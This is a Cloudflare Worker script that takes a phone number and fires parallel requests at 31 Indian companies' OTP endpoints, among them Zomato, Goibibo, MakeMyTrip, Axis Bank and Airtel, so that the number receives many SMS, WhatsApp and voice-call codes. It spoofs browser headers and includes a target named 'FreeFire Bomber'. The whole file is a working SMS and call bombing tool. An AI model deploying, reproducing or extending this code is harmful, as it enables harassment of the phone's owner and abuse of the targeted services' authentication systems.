/**
 * Cloudflare Worker: Phone API Fan-Out (31 proven endpoints)
 * Runtime: ES Modules, zero deps
 */
const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, PUT, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type, Authorization, X-Requested-With",
};
const T = 8000;
const UA = "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36";
const UO = "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5";

function targets(num) {
  const n = num.replace(/^(?:\+?91)/, "");
  const J = (o) => JSON.stringify(o);
  const F = { "Content-Type": "application/json" };
  const URLENC = { "Content-Type": "application/x-www-form-urlencoded" };
  const a = (name, type, url, method, headers, body) => ({ name, type, url, method, headers, body });

  return [
    // ---- 31 Fulfilled (from test run 9580465895) ----
    a("StudyPanda SMS","SMS","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"1"})),
    a("StudyPanda WA","WhatsApp","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"2"})),
    a("StudyPanda SciFun","SMS",`https://studypanda.live/api/scienceandfun/login?phone=${n}`,"GET",{}),
    a("StudyPanda Vibrant","SMS",`https://studypanda.live/api/vibrant/login?phone=${n}`,"GET",{}),
    a("Flipkart Pixel","SMS",`https://img1a.flixcart.com/batman-returns/batman-returns/p/images/logo_lite-cbb357.png`,"GET",{Host:"img1a.flixcart.com",Connection:"keep-alive","User-Agent":UO,Accept:"*/*",Referer:`https://www.flipkart.com/login/verify?type=mobile&verificationType=otp&loginIdentifier=${n}`,"Accept-Encoding":"gzip, deflate"}),
    a("GoKwik","SMS","https://gkx.gokwik.co/v3/gkstrict/auth/otp/send","POST",F,J({phone:n,country:"in"})),
    a("Hungama","SMS","https://communication.api.hungama.com/v1/communication/otp","POST",F,J({mobileNo:n,countryCode:"+91",appCode:"un",messageId:"1",device:"web"})),
    a("Smytten","SMS","https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode","POST",F,J({phone:n,email:"test@example.com"})),
    a("Animall","SMS","https://animall.in/zap/auth/login","POST",F,J({phone:n,signupPlatform:"NATIVE_ANDROID"})),
    a("InstaCash","SMS","https://getinstacash.in/sell/getData.php","POST",{Host:"getinstacash.in",Accept:"*/*","X-Requested-With":"XMLHttpRequest","User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded; charset=UTF-8",Origin:"https://getinstacash.in",Referer:"https://getinstacash.in/sell/login"},`type=sendOTP&mobile=${n}`),
    a("FreeFire Bomber","SMS",`https://freefire-api.ct.ws/bomber4.php?phone=${n}&duration=10`,"GET",{"User-Agent":"Mozilla/5.0"}),
    a("KPN Fresh","SMS","https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB","POST",F,J({phone_number:{number:n,country_code:"+91"}})),
    a("GoPink Cabs","SMS","https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php","POST",URLENC,`check_mobile_number=1&contact=${n}`),
    a("Zomato","SMS","https://www.zomato.com/php/asyncLogin.php","POST",URLENC,`phone=${n}`),
    a("Airtel Thanks","SMS","https://www.airtel.in/thanks-app/otp","POST",F,J({mobile:n})),
    a("Byjus","SMS","https://byjus.com/api/otp/send","POST",F,J({phone:n})),
    a("Pristyn Care","SMS","https://www.pristyncare.com/api/otp","POST",F,J({mobile:n})),
    a("Axis Bank","SMS","https://www.axisbank.com/api/otp","POST",F,J({phone:n})),
    a("Goibibo SMS","SMS","https://goibibo.com/api/v2/login/sendotp","POST",F,J({number:n,otpOnCall:true})),
    a("Goibibo SMS 2","SMS","https://goibibo.com/gw/login-register/v1/sendOTP","POST",F,J({mobileNumber:n})),
    a("Goibibo Call","Call","https://goibibo.com/api/v1/customers/sendOtp","POST",F,J({mobileNumber:n})),
    a("Goibibo SMS 3","SMS","https://goibibo.com/api/v2/otpgenerate","POST",F,J({phone:n,countryCode:"91"})),
    a("Goibibo SMS 4","SMS","https://goibibo.com/v3/auth/otp","POST",F,J({number:n,otpOnCall:true})),
    a("Makemytrip SMS 2","SMS","https://makemytrip.com/v1/user/otplogin","POST",F,J({phone:n,countryCode:"91"})),
    a("Goibibo SMS 7","SMS","https://goibibo.com/api/v2/auth/send-otp","POST",F,J({phoneNumber:n,otpType:"voice"})),
    a("Goibibo WA 2","WhatsApp","https://goibibo.com/v1/user/otplogin","POST",F,J({phoneNumber:n,otpType:"voice"})),
    a("Goibibo Call 4","Call","https://goibibo.com/api/v1/customers/sendOtp","POST",F,J({phoneNumber:n,otpType:"voice"})),
    a("Goibibo Call 5","Call","https://goibibo.com/api/v2/login/sendotp","POST",F,J({number:n,otpOnCall:true})),
    a("Makemytrip Call 5","Call","https://makemytrip.com/gw/login-register/v1/sendOTP","POST",F,J({mobile:n})),
    a("Goibibo SMS 8","SMS","https://goibibo.com/gw/login-register/v1/sendOTP","POST",F,J({phoneNumber:n,otpType:"voice"})),
    a("Makemytrip Call 6","Call","https://makemytrip.com/v3/auth/otp","POST",F,J({number:n,otpOnCall:true}))
  ];
}

function splitUrl(fullUrl) {
  try {
    const u = new URL(fullUrl);
    return { base: `${u.protocol}//${u.host}`, endpoint: u.pathname + (u.search || "") };
  } catch {
    return { base: fullUrl, endpoint: "" };
  }
}

const json = (p, s=200) => new Response(JSON.stringify(p, null, 2), { status: s, headers: { "Content-Type": "application/json; charset=utf-8", ...CORS } });

function phone(url) {
  const { search, searchParams } = url;
  if (!search || search === "?") return null;
  const v = searchParams.get("num") ?? searchParams.get("phone");
  if (v !== null) return v.trim() || null;
  const raw = decodeURIComponent(search.slice(1)).trim();
  return raw && !raw.includes("=") ? raw : null;
}

async function call(cfg) {
  const t0 = Date.now();
  const opts = { method: cfg.method || "GET", headers: cfg.headers || {}, signal: AbortSignal.timeout(T) };
  if (cfg.body !== undefined && cfg.method !== "GET" && cfg.method !== "HEAD") opts.body = cfg.body;
  const r = await fetch(cfg.url, opts);
  const ms = Date.now() - t0;
  const ct = r.headers.get("content-type") || "";
  const txt = await r.text();
  let data;

  if (ct.includes("image/") || txt.startsWith("\u0089PNG") || txt.startsWith("\uFFFD\uFFFD")) {
    data = `[binary ${ct || "unknown"} ${txt.length}b — omitted]`;
  } else if (ct.includes("text/html") || /^\s*<!doctype html/i.test(txt) || /^\s*<html/i.test(txt)) {
    const stripped = txt.replace(/<[^>]*>/g, " ").replace(/\s+/g, " ").trim();
    data = `[html ${stripped.length}b] ${stripped.slice(0, 200)}`;
  } else {
    try { data = JSON.parse(txt); } catch { data = txt.length > 800 ? txt.slice(0, 800) + "…[truncated]" : txt; }
  }

  if (!r.ok) { const e = new Error(`HTTP ${r.status} ${r.statusText}`); e.httpStatus = r.status; e.responseBody = data; e.durationMs = ms; throw e; }
  return { httpStatus: r.status, durationMs: ms, data };
}

export default {
  async fetch(req) {
    if (req.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });
    const url = new URL(req.url);
    const path = url.pathname.replace(/\/+$/, "") || "/";
    if (path !== "/test-num") return json({ success: false, error: "Not Found", message: `Use '/test-num?<number>'` }, 404);

    const raw = phone(url);
    if (!raw) return json({ success: false, error: "Bad Request", message: "Missing phone number. Use '/test-num?num=<number>'." }, 400);
    const num = raw.replace(/[\s()-]/g, "");
    if (!/^\+?\d{7,15}$/.test(num)) return json({ success: false, error: "Bad Request", message: "Invalid phone number format." }, 400);

    const apis = targets(num);
    const t0 = Date.now();
    const settled = await Promise.allSettled(apis.map(call));

    const results = settled.map((o, i) => {
      const cfg = apis[i];
      const { base, endpoint } = splitUrl(cfg.url);
      const baseInfo = { api: cfg.name, type: cfg.type, method: cfg.method, base, endpoint };
      if (o.status === "fulfilled") {
        return { ...baseInfo, status: "fulfilled", httpStatus: o.value.httpStatus, durationMs: o.value.durationMs, response: o.value.data };
      }
      const r = o.reason, isT = r?.name === "TimeoutError" || r?.name === "AbortError";
      return { ...baseInfo, status: "rejected", httpStatus: r?.httpStatus ?? null, durationMs: r?.durationMs ?? null, error: isT ? `Timeout ${T}ms` : (r?.message || "Unknown"), response: r?.responseBody ?? null };
    });

    const succeededApis = results
      .filter(r => r.status === "fulfilled" && (r.httpStatus ?? 0) < 400)
      .map(r => ({
        api: r.api,
        type: r.type,
        method: r.method,
        base: r.base,
        endpoint: r.endpoint,
        url: r.base + r.endpoint,
        httpStatus: r.httpStatus,
        durationMs: r.durationMs
      }));

    const byType = results.reduce((m, r) => {
      (m[r.type] ??= { fulfilled: 0, rejected: 0 })[r.status]++;
      return m;
    }, {});

    return json({
      success: true,
      number: num,
      summary: {
        total: results.length,
        fulfilled: succeededApis.length,
        rejected: results.length - succeededApis.length,
        totalDurationMs: Date.now() - t0,
        byType
      },
      succeededApis
    });
  },
};
